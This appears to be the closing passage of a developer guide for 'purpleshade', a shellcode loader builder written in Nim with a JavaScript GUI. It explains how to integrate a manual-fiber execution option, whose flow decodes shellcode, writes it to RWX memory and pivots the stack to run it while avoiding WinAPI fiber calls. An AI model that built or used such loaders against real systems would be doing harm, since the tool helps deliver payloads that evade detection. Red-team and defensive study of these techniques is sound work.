    state.fibersManual = e.target.checked;
    updatePreview();
});
```

**4. APIs (line 1226):**
```javascript
fibers: ['ConvertThreadToFiber', 'CreateFiber', 'SwitchToFiber', 'DeleteFiber', 'VirtualFree'],
```

**5. API logic (line 2058):**
```javascript
if (state.fibers && !isRemote) {
    if (!state.fibersManual) {
        winapiFuncs.push(...winapiData.fibers);
    } else {
        if (!winapiFuncs.includes('VirtualFree')) {
            winapiFuncs.push('VirtualFree');
        }
    }
}
```

**6. Flow (line 974):**
```javascript
fibersManual: [
    'Initialize process',
    'Decode shellcode',
    'Allocate RWX memory for shellcode (VirtualAlloc or NtAllocateVirtualMemory)',
    'Write shellcode to memory',
    'Allocate RW memory for fiber stack - 64KB (VirtualAlloc or NtAllocateVirtualMemory)',
    'Setup manual fiber context (target RSP, target RIP)',
    'Perform direct stack pivot - NO WINAPI FIBER CALLS!',
    'Shellcode executes in new stack context',
    'Cleanup (VirtualFree × 2)'
],
```

**7. Flow selection (line 2290):**
```javascript
} else if (state.fibers) {
    if (state.fibersManual) {
        flow.push(...flowData.local.fibersManual);
    } else {
        flow.push(...flowData.local.fibers);
    }
```

**8. Command (line 2548):**
```javascript
if (state.fibers) {
    if (state.fibersManual) {
        cmd += ` --fibers-manual`;
    } else {
        cmd += ` --fibers`;
    }
}
```

This complete example shows all 8 steps working together to create a fully-functional GUI integration.

---

## Summary

### Key Principles

1. **Always use conditional compilation** for optional features
2. **Respect dependency order** in include statements
3. **Test in isolation** before integration
4. **Document your code** with clear comments
5. **Follow naming conventions** for consistency

### Quick Reference

**Adding a feature:**
1. Define flag in `core/constants.nim`
2. Create module in appropriate directory
3. Wrap code in `when USE_FEATURE:` block
4. Add to `purpleshade.nim` and `generate_single.py`
5. Add CLI option to `builder/all_builder.nim`
6. Integrate into `loader/execution.nim`
7. Regenerate, compile, test

**Testing:**
```bash
python generate_single.py
nim c -d:release purpleshade.nim
./purpleshade_builder.exe build -i calc.bin -o test.exe --my-feature --debug
./test.exe
```

---

**For architecture details, see:** [STRUCTURE.md](STRUCTURE.md)
